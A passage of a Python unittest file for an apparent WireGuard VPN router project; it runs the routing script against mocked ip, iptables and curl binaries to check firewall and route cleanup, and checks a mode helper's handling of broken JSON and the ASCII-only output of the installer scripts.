            self.assertNotIn("*mangle", off_txt)
            self.assertNotIn("-A FORWARD -j ACCEPT", off_txt)
            self.assertIn("iptables -w 5 -t nat -D POSTROUTING -j VPN_POSTROUTING", off_txt)
            self.assertIn("iptables -w 5 -t mangle -F BYPASS_MAC", off_txt)
            self.assertIn("iptables -w 5 -t mangle -X TG_DIRECT", off_txt)
            self.assertIn("iptables -w 5 -t mangle -X AI_DIRECT", off_txt)

    def test_vpn_route_clean_host_and_transition_cleanup(self):
        vr_path = os.path.join(REPO_ROOT, "etc", "wireguard", "vpn-route.sh")
        with open(vr_path, encoding="utf-8", newline="") as f:
            txt = f.read()
        self.assertIn("ip route flush table 100", txt)
        self.assertIn("if ip link show dev wg0 >/dev/null 2>&1; then", txt)
        self.assertIn("socks5h://127.0.0.1:10808", txt)
        self.assertIn("socks5h://127.0.0.1:10810", txt)
        bash = _find_bash()
        if not bash:
            self.skipTest("bash not available")
        with tempfile.TemporaryDirectory() as tmpdir:
            bin_dir = os.path.join(tmpdir, "bin")
            fake_sys_net = os.path.join(tmpdir, "sys_net")
            fake_etc = os.path.join(tmpdir, "etc_wg")
            fake_run = os.path.join(tmpdir, "run")
            os.makedirs(bin_dir, exist_ok=True)
            os.makedirs(os.path.join(fake_sys_net, "eth0"), exist_ok=True)
            os.makedirs(fake_etc, exist_ok=True)
            os.makedirs(fake_run, exist_ok=True)
            ru_zone = os.path.join(fake_etc, "ru.zone")
            if os.path.exists(ru_zone):
                os.remove(ru_zone)
            cmd_log = os.path.join(tmpdir, "cmds.log").replace(os.sep, "/")
            bin_posix = bin_dir.replace(os.sep, "/")
            if os.name == "nt":
                bin_posix = subprocess.run([bash, "-c", f'cygpath -u "{bin_posix}"'], capture_output=True, text=True, check=True).stdout.strip()

            def _mk(name, body):
                p = os.path.join(bin_dir, name)
                with open(p, "w", encoding="utf-8", newline="\n") as f:
                    f.write("#!/bin/bash\n" + body + "\n")
                os.chmod(p, 0o755)

            _mk("sysctl", f'echo "sysctl $*" >> "{cmd_log}"\nexit 0')
            _mk("ip", f'echo "ip $*" >> "{cmd_log}"\nif [ "$1" = "-4" ] && [ "$2" = "route" ]; then echo "default via 192.168.0.1 dev eth0"; exit 0; fi\nif [ "$1" = "link" ]; then exit 1; fi\nexit 0')
            _mk("ipset", 'if [ "${1:-}" = "restore" ]; then cat >/dev/null; fi\nexit 0')
            _mk("flock", "exit 0")
            _mk("tc", "exit 0")
            _mk("iptables-restore", f'echo "iptables-restore $*" >> "{cmd_log}"\ncat >> "{cmd_log}"\nexit 0')
            _mk("iptables", f'''echo "iptables $*" >> "{cmd_log}"
if [ "${{4:-}}" = "mangle" ] && [ "${{5:-}}" = "-S" ] && [ "${{6:-}}" = "PREROUTING" ]; then
  echo "-A PREROUTING -i eth0 -j BYPASS_MAC"
  echo "-A PREROUTING -i eth0 -j TG_DIRECT"
  exit 0
fi
if [ "${{4:-}}" = "mangle" ] && [ "${{5:-}}" = "-S" ] && [ "${{6:-}}" = "OUTPUT" ]; then
  echo "-A OUTPUT -p tcp --dport 443 -d 1.1.1.1 -j MARK --set-xmark 0x64/0xff"
  exit 0
fi
if [ "${{4:-}}" = "nat" ] && [ "${{5:-}}" = "-S" ] && [ "${{6:-}}" = "PREROUTING" ]; then
  echo "-A PREROUTING -i eth0 -p tcp -m set --match-set ai_ips dst -j REDIRECT --to-ports 12345"
  exit 0
fi
for a in "$@"; do if [ "$a" = "-D" ]; then exit 1; fi; done
exit 0''')
            _mk("curl", f'echo "curl $*" >> "{cmd_log}"\nexit 22')

            patched = txt
            patched = patched.replace(
                'export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"',
                f'export PATH="{bin_posix}:$PATH"',
            )
            patched = patched.replace("/sys/class/net/", fake_sys_net.replace(os.sep, "/") + "/")
            patched = patched.replace("/etc/wireguard/", fake_etc.replace(os.sep, "/") + "/")
            patched = patched.replace("/run/vpn-route.lock", os.path.join(fake_run, "vpn-route.lock").replace(os.sep, "/"))
            patched = patched.replace("/run/ru-zone.status", os.path.join(fake_run, "ru-zone.status").replace(os.sep, "/"))
            patched = patched.replace("/etc/vpnpi/install.env", os.path.join(tmpdir, "no-install.env").replace(os.sep, "/"))
            patched = patched.replace("/proc/net/if_inet6", os.path.join(tmpdir, "no-inet6").replace(os.sep, "/"))
            patched = patched.replace(
                "set -euo pipefail\n",
                'set -euo pipefail\ncommand() {\n  if [ "${1:-}" = "-v" ] && { [ "${2:-}" = "ip6tables" ] || [ "${2:-}" = "ip6tables-restore" ]; }; then return 1; fi\n  builtin command "$@"\n}\n',
                1,
            )
            sh_p = os.path.join(tmpdir, "vr_clean.sh")
            with open(sh_p, "w", encoding="utf-8", newline="\n") as f:
                f.write(patched)
            os.chmod(sh_p, 0o755)
            res = subprocess.run([bash, sh_p], capture_output=True, text=True, timeout=15)
            self.assertEqual(res.returncode, 0, res.stderr)
            with open(cmd_log, encoding="utf-8") as cf:
                log_txt = cf.read()
            self.assertNotIn("net.ipv4.ip_forward=1", log_txt)
            self.assertNotIn("-F PREROUTING", log_txt)
            self.assertNotIn("-F OUTPUT", log_txt)
            self.assertNotIn("-F POSTROUTING", log_txt)
            self.assertNotIn("-A FORWARD -j ACCEPT", log_txt)
            self.assertIn("iptables -w 5 -t mangle -D PREROUTING -i eth0 -j BYPASS_MAC", log_txt)
            self.assertIn("iptables -w 5 -t mangle -D PREROUTING -i eth0 -j TG_DIRECT", log_txt)
            self.assertIn("iptables -w 5 -t mangle -D OUTPUT -p tcp --dport 443 -d 1.1.1.1 -j MARK --set-xmark 0x64/0xff", log_txt)
            self.assertIn("iptables -w 5 -t nat -D PREROUTING -i eth0 -p tcp -m set --match-set ai_ips dst -j REDIRECT --to-ports 12345", log_txt)
            self.assertIn("ip route flush table 100", log_txt)
            self.assertIn("curl -4fsSL", log_txt)
            self.assertNotIn("--interface wg0", log_txt)


class TestAiNodeShRuntime(unittest.TestCase):
    def test_ai_node_sh_fast_label_and_corrupt_json(self):
        sh_path = os.path.join(REPO_ROOT, "usr", "local", "bin", "ai-node.sh")
        with open(sh_path, encoding="utf-8", newline="") as f:
            txt = f.read()
        self.assertIn('fast) echo "Быстрый (fast)" ;;', txt)
        self.assertIn("{best|status [--raw]}", txt)

        bash = _find_bash()
        if bash:
            m_lbl = re.search(r"(mode_label\(\)\s*\{.*?\n\})", txt, re.S)
            self.assertIsNotNone(m_lbl)
            res = subprocess.run([bash, "-c", m_lbl.group(1) + "\nmode_label fast\n"], capture_output=True, text=True, timeout=5)
            self.assertEqual(res.returncode, 0)
            self.assertEqual(res.stdout.strip(), "Быстрый (fast)")

        m_get = re.search(r"get_mode\(\)\s*\{\s*python3 - \"\$CFG\" <<'PY'\n(.*?)\nPY", txt, re.S)
        m_redir = re.search(r"get_redir_mode\(\)\s*\{\s*python3 - \"\$CFG\" <<'PY'\n(.*?)\nPY", txt, re.S)
        with tempfile.NamedTemporaryFile("w", suffix=".json", encoding="utf-8", delete=False) as tf:
            tf.write("{broken json")
            bad_cfg = tf.name
        try:
            for code in (m_get.group(1), m_redir.group(1)):
                r = subprocess.run([sys.executable, "-c", code, bad_cfg], capture_output=True, text=True, timeout=5)
                self.assertNotEqual(r.returncode, 0)
                self.assertIn("Ошибка чтения конфига", r.stderr)
                self.assertNotIn("Traceback", r.stderr)
        finally:
            os.unlink(bad_cfg)


class TestCliScriptsAsciiOnlyOutput(unittest.TestCase):
    def test_no_non_ascii_in_code_or_output_strings(self):
        for name in ("install.sh", "update.sh", "restore.sh"):
            path = os.path.join(REPO_ROOT, name)
            with open(path, "rb") as f:
                raw = f.read()
            self.assertNotIn(b"\r", raw, f"CR byte found in {name}")
            for lineno, line in enumerate(raw.decode("utf-8").splitlines(), 1):
                if line.lstrip().startswith("#"):
                    continue
                non_ascii = [ch for ch in line if ord(ch) > 127]
                self.assertEqual(non_ascii, [], f"{name}:{lineno} has non-ASCII chars: {line!r}")

    def test_cli_help_and_non_root_output_are_ascii(self):
        bash = _find_bash()
        if not bash:
            self.skipTest("bash binary not installed")
        for script in ("install.sh", "update.sh"):
            full = os.path.join(REPO_ROOT, script)
            res = subprocess.run([bash, full, "--help"], capture_output=True, text=True, timeout=10)
            self.assertEqual(res.returncode, 0, res.stderr)
            self.assertTrue((res.stdout + res.stderr).isascii(), f"Non-ASCII help output from {script}")


if __name__ == "__main__":
    unittest.main()
